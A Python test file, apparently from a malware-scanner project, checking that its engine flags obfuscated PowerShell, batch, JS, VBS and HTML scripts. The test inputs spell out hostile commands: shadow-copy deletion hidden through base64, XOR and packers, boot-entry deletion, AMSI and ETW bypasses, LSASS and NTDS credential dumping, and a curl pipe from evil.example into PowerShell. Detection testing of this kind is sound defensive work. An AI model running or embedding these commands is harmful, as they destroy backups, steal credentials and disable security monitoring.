        "iex ([char](0x75 -bxor 0x03) + [char](0x73) + [char](0x73) + "
        "'admin delete shadows /all /quiet')",
        filename="charmath.ps1",
    )
    assert char_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in char_res.signals
    assert "intent_inline_exec" in char_res.signals


def test_powershell_scriptblock_byte_array_and_nested_base64() -> None:
    b64 = base64.b64encode(b"vssadmin delete shadows /all /quiet").decode()
    sb_res = analyze_text(
        f"$d=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64}')); "
        "$sb=[ScriptBlock]::Create($d); $sb.Invoke()",
        filename="sb.ps1",
    )
    assert sb_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in sb_res.signals
    assert "intent_obfuscated_command" in sb_res.signals

    bytes_literal = ",".join(str(b) for b in b"vssadmin delete shadows /all /quiet")
    byte_res = analyze_text(
        "iex ([Text.Encoding]::UTF8.GetString([byte[]](" + bytes_literal + ")))",
        filename="bytes.ps1",
    )
    assert byte_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in byte_res.signals

    inner = base64.b64encode(b"vssadmin delete shadows /all /quiet").decode()
    outer = base64.b64encode(
        ("powershell -enc " + inner).encode("utf-16-le")
    ).decode()
    nested_res = analyze_text(f"powershell -enc {outer}\n", filename="nested.ps1")
    assert nested_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in nested_res.signals
    assert any(f.decoded for f in nested_res.findings)


def test_powershell_amsi_etw_and_reflective_load_tamper() -> None:
    amsi = analyze_text(
        "$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); "
        "$b=$a.GetField('amsiInitFailed','NonPublic,Static'); $b.SetValue($null,$true)",
        filename="amsi.ps1",
    )
    assert amsi.verdict == "suspicious"
    assert "intent_amsi_bypass" in amsi.signals

    etw = analyze_text(
        "$p=[System.Runtime.InteropServices.Marshal]::GetProcAddress("
        "([System.Runtime.InteropServices.Marshal]::GetModuleHandle('ntdll.dll')),"
        "'EtwEventWrite'); [System.Runtime.InteropServices.Marshal]::WriteByte($p,0,0xC3)",
        filename="etw.ps1",
    )
    assert etw.verdict == "suspicious"
    assert "intent_etw_bypass" in etw.signals

    refl = analyze_text(
        "$b=[Convert]::FromBase64String('AQIDBA=='); "
        "[Reflection.Assembly]::Load($b).GetType('X').GetMethod('Run').Invoke($null,@())",
        filename="reflect.ps1",
    )
    assert refl.verdict == "suspicious"
    assert "intent_reflective_load" in refl.signals


def test_powershell_invoke_command_and_ampersand_block_scan_all_commands() -> None:
    res = analyze_text(
        "Invoke-Command -ScriptBlock { vssadmin delete shadows /all /quiet; "
        "bcdedit /delete {current} /f }",
        filename="block.ps1",
    )
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals
    assert "intent_boot_entry_delete" in res.signals
    assert "intent_inline_exec" in res.signals

    amp = analyze_text(
        'powershell -Command "& { vssadmin delete shadows /all /quiet; '
        'bcdedit /delete {current} /f }"',
        filename="amp.bat",
    )
    assert amp.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in amp.signals
    assert "intent_boot_entry_delete" in amp.signals


def test_scheduled_task_and_service_binpath_decode_embedded_payload() -> None:
    enc = base64.b64encode(b"vssadmin delete shadows /all /quiet").decode("ascii")
    enc_utf16 = base64.b64encode(
        "vssadmin delete shadows /all /quiet".encode("utf-16-le")
    ).decode("ascii")
    task = analyze_text(
        "New-ScheduledTaskAction -Execute 'powershell.exe' "
        f"-Argument '-NoP -W Hidden -Enc {enc_utf16}'",
        filename="task.ps1",
    )
    assert task.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in task.signals
    assert "intent_persist_scheduledtask_ps" in task.signals
    assert "intent_hidden_invocation" in task.signals

    svc = analyze_text(
        f'sc create Updater binPath= "powershell -NoP -W Hidden -Enc {enc_utf16}" start= auto',
        filename="svc.bat",
    )
    assert svc.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in svc.signals
    assert "intent_persist_service_suspicious" in svc.signals

    benign_task = analyze_text(
        "New-ScheduledTaskAction -Execute 'powershell.exe' "
        "-Argument '-NoProfile -File C:\\Scripts\\backup.ps1'",
        filename="task.ps1",
    )
    assert benign_task.verdict == "clean"
    benign_svc = analyze_text(
        'sc create MyApp binPath= "C:\\Program Files\\MyApp\\svc.exe" start= auto',
        filename="svc.bat",
    )
    assert benign_svc.verdict == "clean"
    # enc 变量仅用于确保编码字符串本身不是固定样本特征
    assert len(enc) > 8


def test_batch_for_literal_curl_pipe_and_credential_dump_detection() -> None:
    for_lit = analyze_text(
        'for /f "tokens=*" %%a in ("vssadmin delete shadows /all /quiet") do %%a',
        filename="for.bat",
    )
    assert for_lit.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in for_lit.signals

    pipe = analyze_text(
        "curl http://evil.example/a.ps1 | powershell -", filename="pipe.bat"
    )
    assert pipe.verdict in ("suspicious", "malicious")
    assert "intent_inline_exec" in pipe.signals
    assert "intent_download_exec" in pipe.signals

    procdump = analyze_text(
        "procdump64 -ma lsass.exe C:\\Temp\\lsass.dmp", filename="dump.bat"
    )
    assert procdump.verdict == "suspicious"
    assert "intent_credential_lsass_dump" in procdump.signals

    ntds = analyze_text(
        'ntdsutil "ac i ntds" "ifm" "create full C:\\Temp\\ntds" q q',
        filename="ntds.bat",
    )
    assert ntds.verdict == "suspicious"
    assert "intent_credential_ntds_dump" in ntds.signals


def test_host_script_obfuscation_and_single_line_js_statements() -> None:
    rev = "vssadmin delete shadows /all /quiet"[::-1]
    b64 = base64.b64encode(b"vssadmin delete shadows /all /quiet").decode()
    pct = "".join(f"%{b:02x}" for b in b"vssadmin delete shadows /all /quiet")
    chars = ",".join(str(b) for b in b"vssadmin delete shadows /all /quiet")
    cases = {
        "js_reverse_join": (
            'var sh = new ActiveXObject("WScript.Shell"); '
            f'var s = "{rev}".split("").reverse().join(""); sh.Run(s);'
        ),
        "js_atob": (
            'var sh = new ActiveXObject("WScript.Shell"); '
            f'var s = atob("{b64}"); sh.Run(s);'
        ),
        "js_unescape": (
            'var sh = new ActiveXObject("WScript.Shell"); '
            f'var s = unescape("{pct}"); sh.Run(s);'
        ),
        "js_fromcharcode_apply": (
            'var sh = new ActiveXObject("WScript.Shell"); '
            f"var s = String.fromCharCode.apply(null, [{chars}]); sh.Run(s);"
        ),
    }
    for name, script in cases.items():
        res = analyze_text(script, filename=f"{name}.js")
        assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
        assert "intent_shadow_wipe" in res.signals, (name, res.signals)

    vbs = analyze_text(
        'Set sh = CreateObject("WScript.Shell")\r\n'
        'x = Join(Split("vssadmin delete shadows /all /quiet", " "), " ")\r\n'
        "sh.Run x, 0\r\n",
        filename="join.vbs",
    )
    assert vbs.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in vbs.signals

    replace_eval = analyze_text(
        'Execute Replace("vssxadmin delete shadows /all /quiet", "x", "")',
        filename="replace.vbs",
    )
    assert replace_eval.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in replace_eval.signals
    assert "intent_obfuscated_command" in replace_eval.signals


def test_heavy_obfuscation_benign_controls_stay_clean() -> None:
    controls = {
        "eventlog_custom_outdir": 'Remove-Item -Recurse -Force "$OutDir\\winevt\\Logs\\RegistryFiles"',
        "ps_array_print": (
            "$a=@('hello','world'); Write-Host ($a -join ' '); "
            "$b='dlrow olleh'.ToCharArray(); [array]::Reverse($b); Write-Host (-join $b)"
        ),
        "js_popup_only": (
            'var sh = new ActiveXObject("WScript.Shell"); '
            'sh.Popup("Vssadmin delete shadows is a phrase in logs");'
        ),
        "vbs_normal_wscript_path": 'Set sh = CreateObject("WScript.Shell")\r\nsh.Run "wscript C:\\Scripts\\logon.vbs", 1\r\n',
    }
    for name, script in controls.items():
        suffix = ".js" if name.startswith("js_") else ".vbs" if name.startswith("vbs_") else ".ps1"
        res = analyze_text(script, filename=f"{name}{suffix}")
        assert res.verdict == "clean", (name, res.to_dict())


def test_html_hta_embedded_obfuscated_script_uses_intent_engine() -> None:
    from dreamav.scan import formats

    b64 = base64.b64encode(b"vssadmin delete shadows /all /quiet").decode()
    html = (
        '<html><body><script language="javascript">'
        'var sh = new ActiveXObject("WScript.Shell"); '
        f'var s = atob("{b64}"); sh.Run(s);'
        "</script></body></html>"
    ).encode("utf-8")
    finding = formats.analyze(html, label="invoice.hta")
    assert finding is not None
    assert finding.verdict in ("suspicious", "malicious")
    assert "html_embedded_script_intent" in finding.signals
    assert "intent_shadow_wipe" in finding.signals

    benign = (
        b'<!doctype html><html><body><script>console.log("hello"); '
        b'document.title = "ok";</script></body></html>'
    )
    assert formats.analyze(benign, label="index.html") is None


def test_powershell_index_slice_replace_chain_and_dotnet_helpers() -> None:
    cmd = "vssadmin delete shadows /all /quiet"
    rev = cmd[::-1]
    cases = {
        "index_reverse_join": (
            f"$a='{rev}'\n"
            "iex (-join $a[($a.Length-1)..0])\n"
        ),
        "index_forward_join": (
            f"$a='{cmd}'\n"
            "iex (-join $a[0..($a.Length-1)])\n"
        ),
        "index_negative_range": (
            f"$a='{rev}'\n"
            "iex $a[-1..-40]\n"
        ),
        "replace_chain": (
            "iex ('vssxadmin delete shadows /all /qZZuiet' "
            "-replace 'x','' -replace 'ZZ','')\n"
        ),
        "regex_replace": (
            "iex ([regex]::Replace('vssxadmin delete shadows /all /quiet','x',''))\n"
        ),
        "string_remove": (
            "$s='vssxadmin delete shadows /all /quiet'.Remove(3,1)\n"
            "iex $s\n"
        ),
        "string_insert": (
            "$t='ssadmin delete shadows /all /quiet'.Insert(0,'v')\n"
            "iex $t\n"
        ),
        "string_concat": (
            "iex ([string]::Concat('vssadmin ','delete shadows /all /quiet'))\n"
        ),
        "dollar_subexpression": "iex $('vssadmin delete shadows /all /quiet')\n",
    }
    for name, script in cases.items():
        res = analyze_text(script, filename=f"{name}.ps1")
        assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
        assert "intent_shadow_wipe" in res.signals, (name, res.signals)


def test_powershell_com_dispatch_reconstructed_commands() -> None:
    cases = {
        "com_var_run": (
            "$sh = New-Object -ComObject WScript.Shell\n"
            "$sh.Run('vssadmin delete shadows /all /quiet', 0, $false)\n"
        ),
        "com_var_exec": (
            "$sh = New-Object -ComObject WScript.Shell\n"
            "$sh.Exec('vssadmin delete shadows /all /quiet')\n"
        ),
        "com_inline_run": (
            '(New-Object -ComObject WScript.Shell).Run("vssadmin delete shadows /all /quiet")\n'
        ),
        "com_shellapp_var": (
            "$app = New-Object -ComObject Shell.Application\n"
            "$app.ShellExecute('cmd.exe', '/c vssadmin delete shadows /all /quiet')\n"
        ),
        "com_shellapp_inline": (
            "(New-Object -ComObject Shell.Application)."
            "ShellExecute('cmd.exe', '/c vssadmin delete shadows /all /quiet')\n"
        ),
    }
    for name, script in cases.items():
        res = analyze_text(script, filename=f"{name}.ps1")
        assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
        assert "intent_shadow_wipe" in res.signals, (name, res.signals)
        assert "intent_ps_com_exec" in res.signals, (name, res.signals)

    benign = analyze_text(
        "$sh = New-Object -ComObject WScript.Shell\n$sh.Run('notepad.exe')\n",
        filename="com_benign.ps1",
    )
    assert benign.verdict == "clean", benign.to_dict()


def test_js_packer_mshta_inline_vbs_colon_and_delayed_expansion() -> None:
    def _packed(payload: str, words: str, count: int) -> str:
        return (
            "eval(function(p,a,c,k,e,d){e=function(c){return c};"
            "if(!''.replace(/^/,String)){while(c--)d[e(c)]=k[c]||e(c);"
            "k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};"
            "while(c--)if(k[c])p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c]);"
            f"return p}}('{payload}',62,{count},'{words}'.split('|'),0,{{}}))"
        )

    packed = _packed(
        'var 0=new ActiveXObject("WScript.Shell");0.Run("1");',
        "sh|vssadmin delete shadows /all /quiet|unused",
        2,
    )
    res = analyze_text(packed, filename="packed.js")
    assert res.verdict in ("suspicious", "malicious"), res.to_dict()
    assert "intent_shadow_wipe" in res.signals
    assert "intent_obfuscated_command" in res.signals

    benign_packed = _packed(
        'var 0=new ActiveXObject("WScript.Shell");0.Popup("1");',
        "sh|hello|unused",
        2,
    )
    benign_res = analyze_text(benign_packed, filename="packed_benign.js")
    assert benign_res.verdict == "clean", benign_res.to_dict()

    mshta_cases = {
        "mshta_vbs": (
            'mshta vbscript:Execute("CreateObject(""WScript.Shell"").'
            'Run ""vssadmin delete shadows /all /quiet"",0")\n'
        ),
        "mshta_js": (
            "mshta \"javascript:var sh=new ActiveXObject('WScript.Shell');"
            "sh.Run('vssadmin delete shadows /all /quiet');\"\n"
        ),
    }
    for name, script in mshta_cases.items():
        r = analyze_text(script, filename=f"{name}.bat")
        assert r.verdict in ("suspicious", "malicious"), (name, r.to_dict())
        assert "intent_shadow_wipe" in r.signals, (name, r.signals)
        assert "intent_inline_exec" in r.signals, (name, r.signals)

    vbs_cases = {
        "vbs_colon_exec": (
            'x = "vssadmin delete shadows /all /quiet": Execute x\n'
        ),
        "vbs_colon_run": (
            'Set sh = CreateObject("WScript.Shell"): '
            'sh.Run "vssadmin delete shadows /all /quiet", 0\n'
        ),
    }
    for name, script in vbs_cases.items():
        r = analyze_text(script, filename=f"{name}.vbs")
        assert r.verdict in ("suspicious", "malicious"), (name, r.to_dict())
        assert "intent_shadow_wipe" in r.signals, (name, r.signals)

    delayed = analyze_text(
        'cmd /v:on /c "set x=vssadmin delete shadows /all /quiet & !x!"\n',
        filename="delayed.bat",
    )
    assert delayed.verdict in ("suspicious", "malicious"), delayed.to_dict()
    assert "intent_shadow_wipe" in delayed.signals
    assert "intent_obfuscated_command" in delayed.signals

    benign_batch = analyze_text(
        "mshta about:blank\n"
        'Set sh = CreateObject("WScript.Shell"): sh.Run "notepad.exe", 0\n',
        filename="benign.bat",
    )
    assert benign_batch.verdict == "clean", benign_batch.to_dict()


def test_heavy_obfuscation_js_template_spread_map_buffer_function_progid() -> None:
    import base64

    cmd = "vssadmin delete shadows /all /quiet"
    b64 = base64.b64encode(cmd.encode()).decode()
    xored = base64.b64encode(bytes(ord(c) ^ 3 for c in cmd)).decode()
    cases = {
        "js_template_literal": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"var s=`{cmd}`; var t=`${{s}}`; sh.Run(t);"
        ),
        "js_spread_reverse": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"var s='{cmd[::-1]}'; var t=[...s].reverse().join(''); sh.Run(t);"
        ),
        "js_array_from_reverse": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"var s='{cmd[::-1]}'; var t=Array.from(s).reverse().join(''); sh.Run(t);"
        ),
        "js_fromcharcode_arith": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            "var s=String.fromCharCode(118+0,115,115,97,100,109,105,110,32,"
            "100,101,108,101,116,101,32,115,104,97,100,111,119,115,32,47,"
            "97,108,108,32,47,113,117,105,101,116); sh.Run(s);"
        ),
        "js_xor_map": (
            "var sh=new ActiveXObject('WScript.Shell'); var k=3; "
            f"var s=atob('{xored}'); "
            "var t=s.split('').map(function(c){return String.fromCharCode("
            "c.charCodeAt(0)^k)}).join(''); sh.Run(t);"
        ),
        "js_new_function": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"var f=new Function('sh.Run(\"{cmd}\")'); f();"
        ),
        "js_buffer_base64": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"var s=Buffer.from('{b64}','base64').toString(); sh.Run(s);"
        ),
        "js_dynamic_progid": (
            "var o=new ActiveXObject('WScript'+'.Shell'); "
            f"var s='{cmd}'; o.Run(s);"
        ),
        "js_settimeout_eval": (
            "var sh=new ActiveXObject('WScript.Shell'); "
            f"setTimeout(\"sh.Run('{cmd}')\", 0);"
        ),
    }
    for name, script in cases.items():
        res = analyze_text(script, filename=f"{name}.js")
        assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
        assert "intent_shadow_wipe" in res.signals, (name, res.signals)

    benign = {
        "benign_template": "var s=`hello world`; var t=[...s].reverse().join(''); console.log(t);",
        "benign_progid_concat": (
            "var fso=new ActiveXObject('Scripting'+'.FileSystemObject'); "
            "var f=fso.GetFolder('C:\\\\Temp');"
        ),
        "benign_node": "require('child_process').execSync('git status');",
    }
    for name, script in benign.items():
        res = analyze_text(script, filename=f"{name}.js")
        assert res.verdict == "clean", (name, res.to_dict())


def test_heavy_obfuscation_vbs_dynamic_progid_chr_arithmetic_and_node() -> None:
    cmd = "vssadmin delete shadows /all /quiet"
    vbs_dynamic = (
        'Set o = CreateObject("WScript" & ".Shell")\n'
        f'o.Run "{cmd}"\n'
    )
    res = analyze_text(vbs_dynamic, filename="dyn.vbs")
    assert res.verdict in ("suspicious", "malicious"), res.to_dict()
    assert "intent_shadow_wipe" in res.signals

    chr_cmd = " & ".join(f"Chr({ord(c)}+0)" for c in cmd)
    vbs_chr = (
        'Set o = CreateObject("WScript.Shell")\n'
        f"o.Run {chr_cmd}\n"
    )
    res = analyze_text(vbs_chr, filename="chr.vbs")
    assert res.verdict in ("suspicious", "malicious"), res.to_dict()
    assert "intent_shadow_wipe" in res.signals

    res = analyze_text(
        f"Execute(\"{cmd}\")\n", filename="exec_paren.vbs"
    )
    assert res.verdict in ("suspicious", "malicious"), res.to_dict()
    assert "intent_shadow_wipe" in res.signals

    node = analyze_text(
        f"require('child_process').execSync('{cmd}');", filename="node.js"
    )
    assert node.verdict in ("suspicious", "malicious"), node.to_dict()
    assert "intent_shadow_wipe" in node.signals
    assert "intent_node_exec" in node.signals


def test_heavy_obfuscation_powershell_xor_char_stream_and_compressed_stream() -> None:
    import base64
    import gzip

    cmd = "vssadmin delete shadows /all /quiet"
    key = 3
    encoded = "".join(chr(ord(c) ^ key) for c in cmd)
    cases = {
        "ps_char_xor_inline": (
            f"$s='{encoded}'; & ([scriptblock]::Create(-join "
            f"($s.ToCharArray() | ForEach-Object {{ [char]($_ -bxor {key}) }})))"
        ),
        "ps_char_xor_percent": (
            f"$s='{encoded}'; $k={key}; "
            "$p = $s.ToCharArray() | % { [char]($_ -bxor $k) }; "
            "& ([scriptblock]::Create(-join $p))"
        ),
        "ps_char_xor_method_foreach": (
            f"$s='{encoded}'; "
            "$p=$s.ToCharArray().ForEach({ [char]($_) -bxor "
            f"{key} }}); & ([scriptblock]::Create(-join $p))"
        ),
        "ps_char_xor_int_cast": (
            f"$s='{encoded}'; & ([scriptblock]::Create(-join "
            f"($s.ToCharArray() | ForEach-Object {{ [char]([int]$_ -bxor {key}) }})))"
        ),
    }
    for name, script in cases.items():
        res = analyze_text(script, filename=f"{name}.ps1")
        assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
        assert "intent_shadow_wipe" in res.signals, (name, res.signals)

    gz_b64 = base64.b64encode(gzip.compress(cmd.encode())).decode()
    compressed = (
        f"$b=[Convert]::FromBase64String('{gz_b64}'); "
        "$ms=New-Object IO.MemoryStream(,$b); "
        "$gz=New-Object IO.Compression.GZipStream($ms,[IO.Compression.CompressionMode]::Decompress); "
        "$sr=New-Object IO.StreamReader($gz); iex $sr.ReadToEnd()"
    )
    res = analyze_text(compressed, filename="gzip.ps1")
    assert res.verdict in ("suspicious", "malicious"), res.to_dict()
    assert "intent_shadow_wipe" in res.signals

    benign = {
        "benign_char_pipeline": (
            "$s='hello world'; $p = $s.ToCharArray() | ForEach-Object "
            "{ [char]($_ -bxor 7) }; Write-Output $p"
        ),
        "benign_gzip": (
            "$b=[Convert]::FromBase64String('"
            + base64.b64encode(gzip.compress(b"hello log line")).decode()
            + "'); $ms=New-Object IO.MemoryStream(,$b); "
            "$gz=New-Object IO.Compression.GZipStream($ms,"
            "[IO.Compression.CompressionMode]::Decompress); "
            "$sr=New-Object IO.StreamReader($gz); Write-Output $sr.ReadToEnd()"
        ),
    }
    for name, script in benign.items():
        res = analyze_text(script, filename=f"{name}.ps1")
        assert res.verdict == "clean", (name, res.to_dict())


def test_html_inline_event_and_javascript_url_scripts() -> None:
    from dreamav.scan import formats

    cmd = "vssadmin delete shadows /all /quiet"
    cases = {
        "event_handler": (
            '<html><body><img src=x onerror="var sh=new ActiveXObject('
            "'WScript.Shell'); sh.Run('"
            + cmd
            + "')\"></body></html>"
        ),
        "event_entity": (
            '<html><body><img src=x onerror="var sh=new ActiveXObject('
            '&quot;WScript.Shell&quot;); sh.Run(&quot;'
            + cmd
            + '&quot;)"></body></html>'
        ),
        "javascript_url": (
            '<html><body><a href="javascript:var sh=new ActiveXObject('
            "'WScript.Shell');sh.Run('"
            + cmd
            + "')\">x</a></body></html>"
        ),
        "vbscript_url": (
            '<html><body><a href="vbscript:Set o=CreateObject(\'WScript.Shell\'):'
            f"o.Run '{cmd}'\">x</a></body></html>"
        ),
    }
    for name, html in cases.items():
        finding = formats.analyze(html.encode("utf-8"), label=f"{name}.html")
        assert finding is not None, name
        assert finding.verdict in ("suspicious", "malicious"), (name, finding)
        assert "html_embedded_script_intent" in finding.signals, (name, finding.signals)
        assert "intent_shadow_wipe" in finding.signals, (name, finding.signals)

    benign = (
        b'<html><body><form onsubmit="return validateForm(this)">'
        b'<button onclick="return false">x</button>'
        b'<a href="javascript:void(0)">menu</a>'
        b'<a href="https://example.com">link</a></form></body></html>'
    )
    assert formats.analyze(benign, label="benign.html") is None

